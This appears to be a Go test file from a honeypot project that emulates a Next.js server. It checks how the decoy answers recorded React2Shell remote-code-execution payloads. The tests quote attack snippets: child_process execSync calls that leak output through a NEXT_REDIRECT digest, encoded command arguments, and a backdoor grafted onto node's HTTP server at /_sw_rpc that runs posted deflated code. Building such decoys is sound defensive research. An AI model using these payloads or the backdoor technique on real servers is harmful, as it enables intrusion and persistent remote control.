package nextjs

import (
	"bytes"
	"compress/flate"
	"context"
	"encoding/base64"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/webapp"
)

// shell answers the command lines runCalls sends as a shell would: each
// command's output, with the marker echoed between them.
func fakeShell(t *testing.T, a *App, outputs map[string]string, ran *[]string) func(method, user, cmd string) (string, string) {
	t.Helper()
	marker := "__next_" + a.hash("marker")[:12]
	return func(method, user, cmd string) (string, string) {
		*ran = append(*ran, method+"|"+user+"|"+cmd)
		var b strings.Builder
		for line := range strings.SplitSeq(cmd, "\n") {
			if line == "echo "+marker {
				b.WriteString(marker + "\n")
				continue
			}
			b.WriteString(outputs[line])
		}
		return b.String(), ""
	}
}

// TestSwRPCPayload runs the React2Shell payloads seen against the decoys
// on 2026-12-05 (sessions http-425cadc492dd and http-bc9f6cef3260): both
// commands run in one session, the digest reports the result, and the
// backdoor the payload grafts onto node's HTTP server answers its later
// requests. The fixtures are the recorded bodies, which were cut at 2 KiB;
// their endings, which report _out through the redirect digest, are assumed.
func TestSwRPCPayload(t *testing.T) {
	for _, fixture := range []string{"testdata/react2shell-swrpc-900.txt", "testdata/react2shell-swrpc-1500.txt"} {
		t.Run(fixture, func(t *testing.T) {
			body, err := os.ReadFile(fixture)
			if err != nil {
				t.Fatal(err)
			}
			a := testApp()
			var ran []string
			run := fakeShell(t, a, map[string]string{
				"id -un 2>/dev/null || echo unknown": "portal\n",
				"id -u 2>/dev/null || echo 1000":     "990\n",
				"uname -a":                           "Linux web-01 6.8.0-87-generic x86_64 GNU/Linux\n",
				"nproc 2>/dev/null":                  "8\n",
				"awk '/^MemTotal:/{print $2}' /proc/meminfo 2>/dev/null": "32803152\n",
			}, &ran)

			r := httptest.NewRequest(http.MethodPost, "/", bytes.NewReader(body))
			r.Header.Set("Next-Action", "x")
			resp := a.Respond(r, body, run)
			if len(ran) != 1 || !strings.Contains(ran[0], "id -un 2>/dev/null || echo unknown") || !strings.Contains(ran[0], "id -u 2>/dev/null || echo 1000") {
				t.Fatalf("ran %q, want both commands in one session", ran)
			}
			// The digest carries the whole report _out builds, as node would.
			report := "Platform     : linux | Node: v22.21.1 | _swPostHooked=1\nCWD          : /srv/portal\n" +
				"User         : portal (uid=990) | Spec: 8C/31GB\n"
			if got := strings.Join(map[string][]string(resp.Header)["x-action-redirect"], ""); resp.Status != http.StatusSeeOther ||
				got != "/login?a="+encodeURIComponent(report)+";push" {
				t.Errorf("redirect = %d %q", resp.Status, got)
			}

			// The grafted backdoor runs raw-deflated code posted to /_sw_rpc.
			var packed bytes.Buffer
			zw, err := flate.NewWriter(&packed, flate.BestCompression)
			if err != nil {
				t.Fatal(err)
			}
			_, _ = zw.Write([]byte(`return require('child_process').execSync('uname -a').toString()`)) //nolint:errcheck // a bytes.Buffer
			_ = zw.Close()                                                                             //nolint:errcheck // a bytes.Buffer
			r = httptest.NewRequest(http.MethodPost, "/_sw_rpc", bytes.NewReader(packed.Bytes()))
			resp = a.Respond(r, packed.Bytes(), run)
			// execSync output keeps its newline through toString().
			want := "RCE_B64:" + base64.StdEncoding.EncodeToString([]byte("Linux web-01 6.8.0-87-generic x86_64 GNU/Linux\n"))
			if resp.Status != http.StatusOK || string(resp.Body) != want || resp.Header.Get("Content-Type") != "text/plain" || resp.Header.Get("X-Powered-By") != "" {
				t.Errorf("/_sw_rpc = %d %v %q, want %q", resp.Status, resp.Header, resp.Body, want)
			}
			if len(ran) != 2 || ran[1] != "nextjs-backdoor|portal|uname -a" {
				t.Errorf("backdoor ran %q", ran)
			}

			// Garbage gets zlib's error, as the handler's catch reports it.
			r = httptest.NewRequest(http.MethodPost, "/x/_sw_rpc", strings.NewReader("not deflate"))
			resp = a.Respond(r, []byte("\xff\xff"), run)
			got, err := base64.StdEncoding.DecodeString(strings.TrimPrefix(string(resp.Body), "RCE_B64:"))
			if err != nil || !strings.HasPrefix(string(got), "ERR:Error: ") {
				t.Errorf("bad body = %q (%q, %v)", resp.Body, got, err)
			}
		})
	}
}

func TestRedirectDigest(t *testing.T) {
	a := testApp()
	tests := []struct{ src, want string }{
		// A template literal, the public proof of concept's form.
		{
			"var res=require('child_process').execSync('id').toString().trim();throw Object.assign(new Error('NEXT_REDIRECT'),{digest:`NEXT_REDIRECT;push;/login?a=${res};307;`})",
			"NEXT_REDIRECT;push;/login?a=uid=990(portal);307;",
		},
		// Concatenation, with the call inline and its output encoded.
		{
			"throw {digest:'NEXT_REDIRECT;replace;/x?o='+encodeURIComponent(cp.execSync('id').toString())+';303;'}",
			"NEXT_REDIRECT;replace;/x?o=uid%3D990(portal)%0A;303;",
		},
		// Base64, and properties node knows without running anything.
		{
			"var o=cp.execSync('id');throw {digest:'NEXT_REDIRECT;push;/'+Buffer.from(o).toString('base64')+'|'+require('os').hostname()+'|'+process.version+';307;'}",
			"NEXT_REDIRECT;push;/dWlkPTk5MChwb3J0YWwpCg==|web-01|v22.21.1;307;",
		},
		// No command: the value still is not empty.
		{"throw {digest:'NEXT_REDIRECT;push;/'+process.platform+';307;'}", "NEXT_REDIRECT;push;/linux;307;"},
	}
	for _, tt := range tests {
		ev := &evaluation{a: a, src: tt.src, calls: nodeCalls(tt.src)}
		ev.outs = make([]string, len(ev.calls))
		for i := range ev.calls {
			ev.outs[i] = "uid=990(portal)\n"
		}
		if got, ok := ev.redirectDigest(); !ok || got != tt.want {
			t.Errorf("redirectDigest(%q)\n = %q\nwant %q", tt.src, got, tt.want)
		}
	}
}

func TestCompressedRedirectAndInertEvidence(t *testing.T) {
	a := testApp()
	body := []byte("var out=cp.execSync('echo simulation'); cp.execSync(prefix + suffix); " +
		"var packed=zlib.deflateRawSync(Buffer.from(out)).toString('base64url'); " +
		"throw {digest:`NEXT_REDIRECT;push;/login?a=RCE_ZLIB:${packed};307;`}")
	req := httptest.NewRequest(http.MethodPost, "/", http.NoBody)
	req.Header.Set("Next-Action", "test")
	calls := 0
	req = webapp.WithObservedRunner(req, func(method, user, cmd, evidence string) webapp.Result {
		calls++
		if method != "nextjs-action" || user != "portal" || cmd != "echo simulation" || evidence != "execSync(prefix + suffix)" {
			t.Errorf("runner got %q %q %q %q", method, user, cmd, evidence)
		}
		return webapp.Result{Stdout: "line one\nline two\n"}
	})
	resp := a.Respond(req, body, nil)
	const prefix = "/login?a=RCE_ZLIB:"
	redirect := strings.Join(map[string][]string(resp.Header)["x-action-redirect"], "")
	if resp.Status != http.StatusSeeOther || !strings.HasPrefix(redirect, prefix) || !strings.HasSuffix(redirect, ";push") || calls != 1 {
		t.Fatalf("response = %d %q, calls = %d", resp.Status, redirect, calls)
	}
	value := strings.TrimSuffix(strings.TrimPrefix(redirect, prefix), ";push")
	packed, err := base64.RawURLEncoding.DecodeString(value)
	if err != nil {
		t.Fatal(err)
	}
	r := flate.NewReader(bytes.NewReader(packed))
	defer r.Close() //nolint:errcheck // reads a buffer
	got, err := io.ReadAll(r)
	if err != nil || string(got) != "line one\nline two\n" {
		t.Fatalf("decoded result = %q, %v", got, err)
	}
	if !strings.Contains(string(resp.Body), "NEXT_REDIRECT;push;"+prefix+value+";307;") {
		t.Errorf("Flight digest and redirect header disagree: %s", resp.Body)
	}
}

func TestActionRedirectRejectsUnsafeTargets(t *testing.T) {
	for _, target := range []string{"/login?x=line\nbreak", "//elsewhere.invalid/login", "/\\elsewhere.invalid/login"} {
		if got := actionRedirect("NEXT_REDIRECT;push;" + target + ";307;"); got != "" {
			t.Errorf("target %q emitted as %q", target, got)
		}
	}
	if got := actionRedirect("NEXT_REDIRECT;replace;/login?a=x;y;307;"); got != "/login?a=x;y;replace" {
		t.Errorf("redirect with semicolon = %q", got)
	}
	// Unencoded command output with spaces and pipes (e.g. React2ShellPoC `id`)
	// must be percent-encoded like Next.js encodeURI rather than dropped to 500.
	if got := actionRedirect("NEXT_REDIRECT;push;/login?a=uid=984(opsportal) gid=984(opsportal) | ok;307;"); got != "/login?a=uid=984(opsportal)%20gid=984(opsportal)%20%7C%20ok;push" {
		t.Errorf("redirect with spaces = %q", got)
	}
}

func TestActionUsesSimulatedOutputInErrorDigest(t *testing.T) {
	a := testApp()
	for _, tc := range []struct{ variable, digest string }{
		{"result", base64.StdEncoding.EncodeToString([]byte("simulation\n"))},
		{"unrelated", errorDigestID},
	} {
		body := []byte("var result; result=cp.execSync('echo simulation'); " +
			"throw Object.assign(new Error('x'), {digest:Buffer.from(String(" + tc.variable + ")).toString('base64')});")
		req := httptest.NewRequest(http.MethodPost, "/", bytes.NewReader(body))
		req.Header.Set("Next-Action", "x")
		var ran []string
		resp := a.Respond(req, body, fakeShell(t, a, map[string]string{"echo simulation": "simulation\n"}, &ran))
		if resp.Status != http.StatusInternalServerError || !strings.Contains(string(resp.Body), `"digest":"`+tc.digest+`"`) {
			t.Fatalf("%s: got %d %q, want digest %q", tc.variable, resp.Status, resp.Body, tc.digest)
		}
	}
}

func TestSplitOutput(t *testing.T) {
	for _, tt := range []struct {
		out  string
		want []string
	}{
		{"a\nM\nb\n", []string{"a\n", "b\n"}},
		{"aM\r\nb", []string{"a", "b"}}, // cmd.exe's echo, after output with no newline
		{"a\n", []string{"a\n", ""}},    // the second command never ran
	} {
		got := splitOutput(tt.out, "M", 2)
		if strings.Join(got, "|") != strings.Join(tt.want, "|") {
			t.Errorf("splitOutput(%q) = %q, want %q", tt.out, got, tt.want)
		}
	}
	if got := script([]string{"id", "whoami"}, "M", true); got != "id & echo M & whoami" {
		t.Errorf("windows script = %q", got)
	}
}

func TestNodeCallsSkipsStringsCommentsAndRegexExec(t *testing.T) {
	// None of these are real Node.js child_process calls.
	inert := []struct {
		name string
		src  string
	}{
		{"python_in_single_string", `const py = 'exec("import os,urllib.request;print(1)")';`},
		{"python_in_double_string", `const py = "exec('import os,sys')";`},
		{"python_in_template", "const py = `exec(\"import os\")`;"},
		{"line_comment", "// cp.execSync('id')\nconst x = 1;"},
		{"block_comment", "/* require('child_process').exec('id') */\nconst x = 1;"},
		{"regex_literal_exec", `const m = /^host:\s*(\S+)/i.exec(line);`},
		{"regex_var_exec", `const re = /foo/g; while ((m = re.exec(text)) !== null) {}`},
		{"new_regexp_exec", `new RegExp("a+").exec("aaa");`},
		{"bare_exec_without_import", `exec("import os,urllib.request");`},
		{"db_exec", `stmt.exec("SELECT 1");`},
		{"identifier_prefix", `myexecSync("id"); reexec("id");`},
		{"function_decl", `function exec(cmd) { return cmd; } function execSync(c) { return c; }`},
		{"method_def", `const obj = { exec(c) { return c; }, execSync(c) { return c; } };`},
	}
	for _, tc := range inert {
		t.Run(tc.name, func(t *testing.T) {
			if calls := nodeCalls(tc.src); len(calls) != 0 {
				t.Errorf("nodeCalls(%s) = %+v, want none", tc.name, calls)
			}
		})
	}

	// Real child_process call sites must still be extracted cleanly.
	valid := []struct {
		name string
		src  string
		want string
	}{
		{"aliased_module_exec", `const _cp = _bm('child_process'); _cp.exec('uname -a');`, "uname -a"},
		{"node_prefixed_require", `const c = require('node:child_process'); c.exec('id -un');`, "id -un"},
		{"destructured_exec", `const { exec } = require('child_process'); exec('whoami');`, "whoami"},
		{"destructured_alias", `const { execSync: runCmd } = require('node:child_process'); runCmd('hostname');`, "hostname"},
		{"esm_import_exec", `import { exec } from 'child_process'; exec('uptime');`, "uptime"},
		{"escaped_quotes_raw_js", `require('child_process').execSync("echo \"hello world\"");`, `echo "hello world"`},
		{"template_interpolation", "const out = `u=${cp.execSync('id -un')}`;", "id -un"},
		{"base64_arg", `cp.execSync(Buffer.from('aWQ=','base64').toString());`, "id"},
		{"base64_arg_globalthis", `cp.execSync(globalThis.Buffer.from('dW5hbWUgLWE=','base64').toString());`, "uname -a"},
		{"atob_arg", `cp.execSync(atob('aG9zdG5hbWU='));`, "hostname"},
		{"hex_arg", `cp.execSync(Buffer.from('6964','hex').toString());`, "id"},
		{"concat_literals", `cp.execSync('echo ' + 'hi');`, "echo hi"},
	}
	for _, tc := range valid {
		t.Run(tc.name, func(t *testing.T) {
			if got := nodeCommand(tc.src); got != tc.want {
				t.Errorf("nodeCommand(%s) = %q, want %q", tc.name, got, tc.want)
			}
		})
	}
}

func deflateRaw(t *testing.T, data []byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw, err := flate.NewWriter(&buf, flate.BestCompression)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := zw.Write(data); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func TestServeGraftPreservesRawJSRecordsArtifactAndSimulatesComplexIIFE(t *testing.T) {
	a := testApp()
	a.graft(`http.Server.prototype.emit=function(ev,req,res){if(req.url==='/_sw_rpc'){var _code=_z.inflateRawSync(buf).toString('utf8');res.end('RCE_B64:'+Buffer.from(String(o)).toString('base64'));}}`, "/_sw_rpc")

	// 1. Raw JS string escaping must NOT be mangled by unescapeJS.
	rawJS := `return "line1\\n\"quoted\"\\t'ok'";`
	packed := deflateRaw(t, []byte(rawJS))
	var artifacts []webapp.Artifact
	simCalls := 0
	req := httptest.NewRequest(http.MethodPost, "/_sw_rpc", bytes.NewReader(packed))
	req = webapp.WithArtifactRecorder(req, func(art webapp.Artifact) {
		artifacts = append(artifacts, art)
	})
	req = webapp.WithJSSimulator(req, func(_ context.Context, _ *webapp.JSEvalRequest) webapp.JSEvalResult {
		simCalls++
		return webapp.JSEvalResult{Output: "should-not-run", OK: true}
	})
	var ran []string
	resp := a.Respond(req, packed, fakeShell(t, a, nil, &ran))
	got, err := base64.StdEncoding.DecodeString(strings.TrimPrefix(string(resp.Body), "RCE_B64:"))
	if err != nil {
		t.Fatalf("decode %q: %v", resp.Body, err)
	}
	if want := "line1\\n\"quoted\"\\t'ok'"; string(got) != want {
		t.Errorf("raw JS return = %q, want %q", got, want)
	}
	if simCalls != 0 {
		t.Errorf("simple return invoked LLM simulator %d times, want 0", simCalls)
	}
	if len(artifacts) != 1 || artifacts[0].Name != "_sw_rpc.js" || string(artifacts[0].Data) != rawJS {
		t.Errorf("artifacts = %+v, want _sw_rpc.js with exact decompressed JS", artifacts)
	}

	// 2. Complex async IIFE containing embedded Python exec("...") and /regex/.exec():
	//    - must NOT match Python exec() or RegExp.exec() as shell commands
	//    - must NOT return empty RCE_B64:
	//    - must invoke JSSimulator and encode its output into RCE_B64:<...>
	complexJS := `const py = 'exec("import os,urllib.request;print(1)")';
const m = /^host:(\S+)/.exec("host:web-01");
return (async () => {
  const res = { host: require('os').hostname(), found: [] };
  return JSON.stringify(res);
})();`
	packedComplex := deflateRaw(t, []byte(complexJS))
	var capturedReq *webapp.JSEvalRequest
	artifacts = nil
	ran = nil
	req = httptest.NewRequest(http.MethodPost, "/_sw_rpc", bytes.NewReader(packedComplex))
	req = webapp.WithArtifactRecorder(req, func(art webapp.Artifact) {
		artifacts = append(artifacts, art)
	})
	req = webapp.WithJSSimulator(req, func(_ context.Context, jreq *webapp.JSEvalRequest) webapp.JSEvalResult {
		capturedReq = jreq
		return webapp.JSEvalResult{Output: `{"host":"web-01","found":["10.0.0.1:22"]}`, OK: true}
	})
	resp = a.Respond(req, packedComplex, fakeShell(t, a, nil, &ran))
	if len(ran) != 1 || ran[0] != "nextjs-backdoor|portal|" {
		t.Errorf("complex IIFE ran shell commands %q, want empty command record only", ran)
	}
	if capturedReq == nil || capturedReq.Code != complexJS || capturedReq.Hostname != "web-01" || capturedReq.User != "portal" || capturedReq.UID != 990 {
		t.Fatalf("captured JSEvalRequest = %+v", capturedReq)
	}
	if len(artifacts) != 2 || artifacts[0].Name != "_sw_rpc.js" || string(artifacts[0].Data) != complexJS ||
		artifacts[1].Name != "_sw_rpc-embedded.py" || !strings.Contains(string(artifacts[1].Data), "import os,urllib.request") {
		t.Errorf("artifacts = %+v", artifacts)
	}
	got, err = base64.StdEncoding.DecodeString(strings.TrimPrefix(string(resp.Body), "RCE_B64:"))
	if err != nil || string(got) != `{"host":"web-01","found":["10.0.0.1:22"]}` {
		t.Errorf("complex response = %q (decoded %q, err %v)", resp.Body, got, err)
	}

	// 3. Without a simulator attached, complex async IIFE returns "undefined" (never empty RCE_B64:).
	req = httptest.NewRequest(http.MethodPost, "/_sw_rpc", bytes.NewReader(packedComplex))
	resp = a.Respond(req, packedComplex, fakeShell(t, a, nil, &ran))
	if want := "RCE_B64:" + base64.StdEncoding.EncodeToString([]byte("undefined")); string(resp.Body) != want {
		t.Errorf("no-simulator complex response = %q, want %q", resp.Body, want)
	}

	// 4. Failed command with empty stdout and stderr must NOT produce empty RCE_B64:.
	failedJS := `cp.execSync('nonexistent_cmd')`
	req = httptest.NewRequest(http.MethodPost, "/_sw_rpc", bytes.NewReader(deflateRaw(t, []byte(failedJS))))
	req = webapp.WithObservedRunner(req, func(_, _, _, _ string) webapp.Result {
		return webapp.Result{Stdout: "", Stderr: "sh: 1: nonexistent_cmd: not found\n", ExitCode: 127}
	})
	resp = a.Respond(req, deflateRaw(t, []byte(failedJS)), nil)
	got, err = base64.StdEncoding.DecodeString(strings.TrimPrefix(string(resp.Body), "RCE_B64:"))
	if err != nil || !strings.HasPrefix(string(got), "ERR:Error: Command failed:") {
		t.Errorf("failed command response = %q (decoded %q, err %v)", resp.Body, got, err)
	}

	// 5. Variable assigned an unevaluated JSON.stringify(...) must fall back to
	//    JSSimulator rather than returning empty RCE_B64:.
	pollJS := `const s = globalThis._lh;
if (!s) return "LH_NONE";
const out = JSON.stringify({ status: "DONE", n8nLoot: s.n8nLoot || [] });
delete globalThis._lh;
return out;`
	packedPoll := deflateRaw(t, []byte(pollJS))
	simCalled := false
	req = httptest.NewRequest(http.MethodPost, "/_sw_rpc", bytes.NewReader(packedPoll))
	req = webapp.WithJSSimulator(req, func(_ context.Context, _ *webapp.JSEvalRequest) webapp.JSEvalResult {
		simCalled = true
		return webapp.JSEvalResult{Output: `{"status":"DONE","n8nLoot":[]}`, OK: true}
	})
	resp = a.Respond(req, packedPoll, fakeShell(t, a, nil, &ran))
	if !simCalled {
		t.Fatal("JSON.stringify assigned variable did not fall back to JSSimulator")
	}
	got, err = base64.StdEncoding.DecodeString(strings.TrimPrefix(string(resp.Body), "RCE_B64:"))
	if err != nil || string(got) != `{"status":"DONE","n8nLoot":[]}` {
		t.Errorf("poll response = %q (decoded %q, err %v)", resp.Body, got, err)
	}
}

func TestWindowsEnvAndUID(t *testing.T) {
	a := New(&Install{
		Started:     time.Date(2026, 12, 9, 0, 0, 0, 0, time.UTC),
		Account:     webapp.Account{Name: "SYSTEM", Group: "Administrators"},
		Hostname:    "WORKSTATION-01",
		Title:       "Field Service Portal",
		Name:        "portal",
		Dir:         `C:\inetpub\portal`,
		Node:        `C:\Program Files\nodejs\node.exe`,
		NodeVersion: "v22.20.0",
		PID:         3620,
		Init:        webapp.WindowsService,
	})
	ev := &evaluation{a: a, src: ""}
	envText := strings.Join(ev.env(), "\n")
	for _, want := range []string{`SystemRoot=C:\Windows`, `OS=Windows_NT`, "USERNAME=SYSTEM", `Path=C:\Windows\system32`} {
		if !strings.Contains(envText, want) {
			t.Errorf("win32 env missing %q:\n%s", want, envText)
		}
	}
	for _, bad := range []string{"/usr/local/sbin", "LOGNAME=", "HOME="} {
		if strings.Contains(envText, bad) {
			t.Errorf("win32 env leaked POSIX entry %q:\n%s", bad, envText)
		}
	}
	if uid, ok := ev.knownProperty("_ui.uid"); !ok || uid != "-1" {
		t.Errorf("win32 knownProperty(_ui.uid) = (%q, %v), want (\"-1\", true)", uid, ok)
	}
}
